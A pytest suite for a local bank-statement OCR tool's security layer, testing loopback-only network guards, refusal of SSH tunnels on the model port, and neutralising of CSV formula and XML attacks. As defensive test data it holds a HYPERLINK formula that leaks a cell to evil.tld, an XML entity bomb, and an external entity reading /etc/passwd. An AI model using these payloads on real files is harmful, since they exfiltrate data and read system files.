import socket

import pytest

from adapters.models import make_client
from security import (
    NetworkBlockedError,
    install_network_guard,
    is_loopback_host,
    require_loopback_url,
    uninstall_network_guard,
)


@pytest.mark.req("REQ-23")
@pytest.mark.parametrize("host", ["localhost", "127.0.0.1", "127.8.0.1", "::1", "[::1]", "::ffff:127.0.0.1"])
def test_loopback_hosts(host):
    assert is_loopback_host(host)


@pytest.mark.req("REQ-23")
@pytest.mark.parametrize("host", ["example.com", "10.0.0.5", "0.0.0.0", "192.168.1.2", "8.8.8.8", "", None])  # noqa: S104  # hosts that must be refused
def test_non_loopback_hosts(host):
    assert not is_loopback_host(host)


@pytest.mark.req("REQ-23")
def test_require_loopback_url():
    assert require_loopback_url("http://127.0.0.1:11434") == "http://127.0.0.1:11434"
    for url in ["https://api.openai.com/v1", "http://10.0.0.2:11434", "ftp://localhost", "localhost:11434"]:
        with pytest.raises(NetworkBlockedError):
            require_loopback_url(url)


@pytest.mark.req("REQ-23")
def test_provider_refuses_remote_url():
    with pytest.raises(NetworkBlockedError):
        make_client("ollama", "https://ollama.example.com")


@pytest.fixture
def guard():
    install_network_guard()
    yield
    uninstall_network_guard()


@pytest.mark.req("REQ-23")
def test_guard_blocks_dns_and_connect(guard):
    with pytest.raises(NetworkBlockedError):
        socket.getaddrinfo("example.com", 443)
    with pytest.raises(NetworkBlockedError):
        socket.create_connection(("93.184.216.34", 80), 1)  # lint-tests: ok the guard blocks it first
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        with pytest.raises(NetworkBlockedError):
            s.connect_ex(("1.1.1.1", 53))
    finally:
        s.close()


@pytest.mark.req("REQ-23")
def test_guard_allows_loopback(guard):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind(("127.0.0.1", 0))
    server.listen(1)
    port = server.getsockname()[1]
    try:
        client = socket.create_connection(("localhost", port), 2)  # lint-tests: ok loopback is allowed
        assert client.getpeername()[1] == port
        client.close()
    finally:
        server.close()


@pytest.mark.req("REQ-23")
def test_guard_uninstalls():
    install_network_guard()
    uninstall_network_guard()
    assert socket.getaddrinfo.__module__ in ("socket", "_socket")


@pytest.mark.req("REQ-05")
def test_model_json_repair():
    from adapters.models import ProviderError
    from adapters.models.ollama import _parse_json, repair_json

    assert _parse_json('{"bank": "Nordbank Test AB"') == {"bank": "Nordbank Test AB"}  # cut off
    assert _parse_json('{"bank": "Nordbank Test AB (fiktiv)\\\'}**}') == {"bank": "Nordbank Test AB (fiktiv)"}
    assert _parse_json('```json\n{"targets": ["a", "b"], "x": 1}\n```') == {"targets": ["a", "b"], "x": 1}
    assert _parse_json('Sure! {"bank": null, "confidence": 0.1} hope that helps') == {"bank": None, "confidence": 0.1}
    assert repair_json("no json at all") is None
    with pytest.raises(ProviderError):
        _parse_json("no json at all")
    with pytest.raises(ProviderError):
        _parse_json("[1, 2]")


# ------------------------------------------------------------------ the model port must be a local model server


@pytest.mark.req("REQ-23")
def test_ssh_tunnel_on_model_port_is_refused(monkeypatch):
    import security
    from domain.errors import UntrustedServer

    monkeypatch.setattr(security, "port_owner", lambda port: ["/usr/bin/ssh"])
    with pytest.raises(UntrustedServer, match="ssh"):
        security.check_model_server("http://127.0.0.1:11434")
    monkeypatch.setattr(security, "port_owner", lambda port: ["/Applications/Ollama.app/Contents/Resources/ollama"])
    owner = security.check_model_server("http://127.0.0.1:11434")
    assert owner is not None
    assert owner.endswith("/ollama")
    monkeypatch.setattr(security, "port_owner", lambda port: [])
    assert security.check_model_server("http://127.0.0.1:11434") is None

    def no_lsof(port):
        raise FileNotFoundError("lsof")

    monkeypatch.setattr(security, "port_owner", no_lsof)
    assert security.check_model_server("http://127.0.0.1:11434") is None


@pytest.mark.req("REQ-23")
@pytest.mark.parametrize(
    ("command", "ok"),
    [
        ("/Applications/Ollama.app/Contents/Resources/ollama", True),
        ("/opt/homebrew/bin/ollama", True),
        ("/Applications/LM Studio.app/Contents/MacOS/LM Studio", True),
        ("/usr/local/bin/llama-server", True),
        ("/usr/bin/ssh", False),
        ("/opt/homebrew/bin/autossh", False),
        ("/Users/x/ollama-tools/socat", False),
        ("/usr/bin/python3", False),
    ],
)
def test_allowed_model_servers(command, ok):
    from security import is_allowed_server

    assert is_allowed_server(command) is ok


@pytest.mark.req("REQ-23")
def test_server_guard_checks_before_calls_and_caches(monkeypatch):
    from adapters.models import local
    from domain.errors import UntrustedServer

    calls = []

    def fake_check(url, allowed):
        calls.append(url)
        if len(calls) > 1:
            raise UntrustedServer("port 11434 is served by '/usr/bin/ssh'")
        return "/opt/homebrew/bin/ollama"

    monkeypatch.setattr(local, "check_model_server", fake_check)
    guard = local.ServerGuard("http://127.0.0.1:11434")
    guard.check()
    guard.check()  # cached: no second lookup
    assert guard.owner == "/opt/homebrew/bin/ollama"
    assert len(calls) == 1
    guard._checked = -1e9  # cache expired: the port changed hands (e.g. Ollama quit, a tunnel took over)
    with pytest.raises(UntrustedServer):
        guard.check()
    assert local.ServerGuard("http://127.0.0.1:1", enabled=False).check() is None


def _check_in_threads(guard, count):
    import threading

    errors = []

    def run():
        try:
            guard.check()
        except Exception as exc:
            errors.append(type(exc).__name__)

    threads = [threading.Thread(target=run) for _ in range(count)]
    for t in threads:
        t.start()
    return threads, errors


def _join(threads):
    for t in threads:
        t.join(10)
    assert not any(t.is_alive() for t in threads)


@pytest.mark.req("REQ-23")
def test_concurrent_guard_checks_share_one_lookup(monkeypatch):
    import threading

    from adapters.models import local

    calls, release = [], threading.Event()

    def slow_check(url, allowed):
        calls.append(url)
        release.wait(0.3)
        return "/opt/homebrew/bin/ollama"

    monkeypatch.setattr(local, "check_model_server", slow_check)
    guard = local.ServerGuard("http://127.0.0.1:11434")
    threads, errors = _check_in_threads(guard, 8)
    _join(threads)
    assert (len(calls), errors) == (1, [])


@pytest.mark.req("REQ-23")
def test_every_concurrent_guard_check_refuses_a_known_bad_owner(monkeypatch):
    from adapters.models import local
    from domain.errors import UntrustedServer

    def refuse(url, allowed):
        raise UntrustedServer("port 11434 is served by '/usr/bin/ssh'")

    monkeypatch.setattr(local, "check_model_server", refuse)
    threads, errors = _check_in_threads(local.ServerGuard("http://127.0.0.1:11434"), 4)
    _join(threads)
    assert errors == ["UntrustedServer"] * 4


@pytest.mark.req("REQ-23")
def test_a_guard_check_waits_for_a_stuck_lookup_at_most_the_lookup_timeout(monkeypatch):
    import threading

    from adapters.models import local

    calls, entered, release = [], threading.Event(), threading.Event()

    def stuck_first(url, allowed):
        calls.append(url)
        if len(calls) == 1:
            entered.set()
            release.wait(10)
        return "/opt/homebrew/bin/ollama"

    monkeypatch.setattr(local, "check_model_server", stuck_first)
    monkeypatch.setattr(local, "LOOKUP_TIMEOUT_S", 0.05)
    guard = local.ServerGuard("http://127.0.0.1:11434")
    first, _ = _check_in_threads(guard, 1)
    assert entered.wait(10)
    guard.check()  # does its own lookup; it never skips the check
    assert len(calls) == 2
    assert first[0].is_alive()
    release.set()
    _join(first)
    guard._checked = -1e9
    guard.check()  # the lock is free again
    assert len(calls) == 3


def _no_lsof(port):
    raise FileNotFoundError("lsof")


def _lsof_timeout(port):
    import subprocess

    raise subprocess.TimeoutExpired("lsof", 5)


@pytest.mark.req("REQ-23")
@pytest.mark.parametrize("owners", [_no_lsof, _lsof_timeout, lambda port: []], ids=["no_lsof", "timeout", "empty"])
def test_an_unknown_port_owner_passes_with_one_warning(monkeypatch, caplog, owners):
    import security
    from adapters.models import local

    monkeypatch.setattr(security, "port_owner", owners)
    guard = local.ServerGuard("http://127.0.0.1:11434")
    with caplog.at_level("WARNING", logger="ocr_reader"):
        guard.check()
        guard._checked = -1e9
        guard.check()
        local.ServerGuard("http://127.0.0.1:11434", enabled=False).check()
    [record] = caplog.records
    assert "not verified" in record.getMessage()
    assert guard.owner is None


@pytest.mark.req("REQ-23")
def test_a_known_port_owner_logs_no_warning(monkeypatch, caplog):
    import security
    from adapters.models import local

    monkeypatch.setattr(security, "port_owner", lambda port: ["/opt/homebrew/bin/ollama"])
    with caplog.at_level("WARNING", logger="ocr_reader"):
        local.ServerGuard("http://127.0.0.1:11434").check()
    assert caplog.records == []


@pytest.mark.req("REQ-23")
def test_real_port_owner_is_local_or_unknown():
    from security import check_model_server

    owner = check_model_server("http://127.0.0.1:11434")  # raises if anything but a model server holds the port
    assert owner is None or "ollama" in owner.lower()


def _injection_report():
    from datetime import date
    from decimal import Decimal

    from domain.report import StatementReport, Transaction

    t = Transaction(
        transaction_id="t1",
        booking_date=date(2024, 1, 2),
        description='=HYPERLINK("http://evil.tld?leak="&A1)',
        amount=Decimal("-21304.16"),
        balance=Decimal("-100.00"),
        counterparty="+cmd",
        reference="@SUM(1)",
        extra={"note": "\tx", "ok": "fine"},
    )
    return StatementReport(transactions=[t])


@pytest.mark.req("REQ-12")
def test_csv_formula_injection_neutralised():
    import csv
    import io

    from domain.export import dialect_csv, standard_csv, wide_csv

    std = next(iter(csv.DictReader(io.StringIO(standard_csv(_injection_report(), source_file="-evil.pdf")))))
    assert std["description"].startswith("'=HYPERLINK")
    assert std["counterparty"] == "'+cmd"
    assert std["reference"] == "'@SUM(1)"
    assert std["source_file"] == "'-evil.pdf"
    assert std["amount"] == "-21304.16"
    assert std["balance"] == "-100.00"

    wide = next(iter(csv.DictReader(io.StringIO(wide_csv(_injection_report())))))
    assert wide["extra.note"] == "'\tx"
    assert wide["extra.ok"] == "fine"
    assert wide["amount"] == "-21304.16"

    rows = list(csv.reader(io.StringIO(dialect_csv(_injection_report(), "handelsbanken")), delimiter=";"))
    header, row = rows[0], rows[1]
    rec = dict(zip(header, row, strict=True))
    assert rec["Text"].startswith("'=HYPERLINK")
    assert rec["Meddelande"] == "'@SUM(1)"
    assert rec["Belopp"] == "-21304,16"


@pytest.mark.req("REQ-25")
def test_build_service_defuses_stdlib_xml():
    import xml.etree.ElementTree as stdlib_et

    from defusedxml.common import DefusedXmlException

    from wiring import build_service

    bomb = '<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;">]><l>&b;</l>'
    external = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'
    build_service(ocr=object(), llm=object())
    build_service(ocr=object(), llm=object())  # idempotent
    for payload in (bomb, external):
        with pytest.raises(DefusedXmlException):
            stdlib_et.fromstring(payload)  # noqa: S314  # asserting the stdlib parser is defused
    assert stdlib_et.fromstring("<a>ok</a>").text == "ok"  # noqa: S314  # trusted literal


@pytest.mark.req("REQ-12")
@pytest.mark.parametrize(
    ("value", "safe"),
    [
        ("\n=1+1", True),
        ("  =HYPERLINK(1)", True),
        (" \t@SUM(1)", True),
        ("\n  -2+3", True),
        ("+cmd", True),
        ("a=b", False),
        ("  plain text", False),
        ("|cmd", False),
        ("", False),
    ],
)
def test_csv_safe_text_neutralises_hidden_formula_starts(value, safe):
    from domain.export import _safe_text

    assert _safe_text(value) == (f"'{value}" if safe else value)


_INVISIBLE = [0xFEFF, 0x200B, 0x00, 0x7F, 0x1F, 0xAD, 0x202E, 0x3000, 0x85]
_FILLERS = [0x3164, 0x115F, 0x1160, 0xFFA0, 0x34F, 0x301, 0x20DD, 0x17B4, 0x2800, 0xFE0E, 0xFE0F, 0xE0100]


@pytest.mark.req("REQ-12")
@pytest.mark.parametrize("lead", _INVISIBLE + _FILLERS)
@pytest.mark.parametrize("start", ["=", "+", "-", "@", chr(0xFF1D), chr(0xFF0B), chr(0xFF0D), chr(0xFF20), chr(0xFE66)])
def test_csv_safe_text_sees_through_invisible_and_fullwidth_starts(lead, start):
    from domain.export import _safe_text

    for value in (f"{start}1+1", f"{chr(lead)}{start}1+1", f"{chr(lead)} {chr(lead)}{start}1+1"):
        assert _safe_text(value) == f"'{value}"  # only the quote is added
    plain = f"{chr(lead)}kaffe{start}"
    assert _safe_text(plain) == plain
    assert _safe_text(chr(lead)) == chr(lead)


_QUOTE_CASES = ["'", "''=1", "'+1", "'abc", "'=1", "=1", "''", "'a=b", "' =1"]


def _round_trip_values():
    cases = ["\n=1+1", "  =HYPERLINK(1)", " \t@SUM(1)", "\n  -2+3", "+cmd", "a=b", "  plain text", "|cmd", ""]
    cases += _QUOTE_CASES
    for lead in _INVISIBLE + _FILLERS:
        for start in ["=", "+", "-", "@", chr(0xFF1D), chr(0xFF0B), chr(0xFF0D), chr(0xFF20), chr(0xFE66)]:
            cases += [f"{start}1+1", f"{chr(lead)}{start}1+1", f"{chr(lead)}kaffe{start}", chr(lead)]
    return cases


@pytest.mark.req("REQ-12")
@pytest.mark.parametrize("value", _round_trip_values())
def test_csv_plain_text_undoes_safe_text(value):
    from domain.export import _safe_text, plain_text

    assert plain_text(_safe_text(value)) == value


@pytest.mark.req("REQ-12")
def test_csv_safe_text_keeps_a_leading_quote_apart_from_the_bare_formula():
    from domain.export import _safe_text

    assert _safe_text("'=1") != _safe_text("=1")
    assert _safe_text("=1") == "'=1"
    assert _safe_text("'=1") == "''=1"


@pytest.mark.req("REQ-12")
@pytest.mark.parametrize("value", ["'", "'abc", "''x", "'a=b", "' b", "'|cmd"])
def test_csv_safe_text_leaves_a_quote_run_without_formula_sign(value):
    from domain.export import _safe_text

    assert _safe_text(value) == value


@pytest.mark.req("REQ-12")
@pytest.mark.parametrize("cell", ["abc", "=1", "", "'", "'abc", "'a=b", "''x"])
def test_csv_plain_text_leaves_a_cell_it_did_not_quote(cell):
    from domain.export import plain_text

    assert plain_text(cell) == cell


@pytest.mark.req("REQ-12")
def test_csv_plain_text_passes_non_strings():
    from domain.export import plain_text

    assert plain_text(None) is None  # pyright: ignore[reportArgumentType]
    assert plain_text(5) == 5  # pyright: ignore[reportArgumentType]
